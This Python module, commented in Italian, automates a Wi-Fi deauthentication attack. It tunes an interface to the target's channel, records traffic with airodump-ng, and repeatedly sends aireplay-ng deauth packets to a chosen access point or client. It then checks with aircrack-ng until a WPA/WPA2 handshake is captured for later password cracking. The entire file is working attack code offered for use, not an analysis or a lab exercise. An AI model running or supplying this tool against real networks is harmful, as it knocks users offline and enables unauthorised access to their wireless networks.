"""
Deauthentication attack per catturare handshake WPA/WPA2.
"""

import subprocess
import threading
import time
import re
import os
import tempfile


class DeauthAttack:
    """Esegue deauthentication attack mirato."""

    def __init__(self, interface):
        self.interface = interface
        self.process = None
        self.running = False
        self.handshake_captured = False
        self.handshake_file = None
        self.callback = None

    def start_attack(self, target_bssid, target_channel, client_mac=None, 
                     packets=10, delay=2, callback=None):
        """
        Avvia deauth attack e cattura handshake.
        
        Args:
            target_bssid: BSSID del target
            target_channel: Canale del target
            client_mac: MAC client specifico (None = broadcast)
            packets: Numero di pacchetti deauth
            delay: Delay tra cicli in secondi
            callback: Callback per stato
        """
        self.callback = callback
        self.running = True
        self.handshake_captured = False
        
        # Crea file temporaneo per handshake
        self.handshake_file = os.path.join(
            tempfile.mkdtemp(prefix='handshake_'), 
            f'handshake_{target_bssid.replace(":", "")}'
        )
        
        # Sintonizza sul canale target
        subprocess.run(
            ['iwconfig', self.interface, 'channel', target_channel],
            capture_output=True, timeout=5
        )
        
        # Avvia airodump-ng per catturare handshake
        airodump_cmd = [
            'airodump-ng',
            '--bssid', target_bssid,
            '--channel', target_channel,
            '--write', self.handshake_file,
            '--output-format', 'pcap',
            self.interface
        ]
        self.dump_process = subprocess.Popen(
            airodump_cmd,
            stdout=subprocess.DEVNULL,
            stderr=subprocess.DEVNULL
        )
        
        time.sleep(2)
        
        # Avvia thread per deauth
        thread = threading.Thread(
            target=self._deauth_loop,
            args=(target_bssid, client_mac, packets, delay),
            daemon=True
        )
        thread.start()
        
        return self.handshake_file

    def _deauth_loop(self, bssid, client_mac, packets, delay):
        """Invia pacchetti deauth in loop."""
        while self.running and not self.handshake_captured:
            # Comando aireplay-ng per deauth
            if client_mac:
                cmd = [
                    'aireplay-ng',
                    '--deauth', str(packets),
                    '-a', bssid,
                    '-c', client_mac,
                    self.interface
                ]
            else:
                cmd = [
                    'aireplay-ng',
                    '--deauth', str(packets),
                    '-a', bssid,
                    self.interface
                ]
            
            result = subprocess.run(cmd, capture_output=True, timeout=30)
            
            if self.callback:
                self.callback(f"Pacchetti deauth inviati a {bssid}")
            
            # Verifica se handshake è stato catturato
            self._check_handshake()
            
            time.sleep(delay)

    def _check_handshake(self):
        """Verifica se è stato catturato un handshake."""
        pcap_file = self.handshake_file + '-01.cap'
        if not os.path.exists(pcap_file):
            return
            
        # Usa aircrack-ng per verificare l'handshake
        result = subprocess.run(
            ['aircrack-ng', pcap_file],
            capture_output=True, text=True, timeout=10
        )
        
        if '1 handshake' in result.stdout:
            self.handshake_captured = True
            if self.callback:
                self.callback(f"Handshake catturato! File: {pcap_file}")

    def stop_attack(self):
        """Ferma l'attacco."""
        self.running = False
        if self.dump_process:
            self.dump_process.terminate()
            try:
                self.dump_process.wait(timeout=5)
            except:
                self.dump_process.kill()

    def get_handshake_path(self):
        """Restituisce il percorso del file handshake."""
        if self.handshake_captured:
            return self.handshake_file + '-01.cap'
        return None
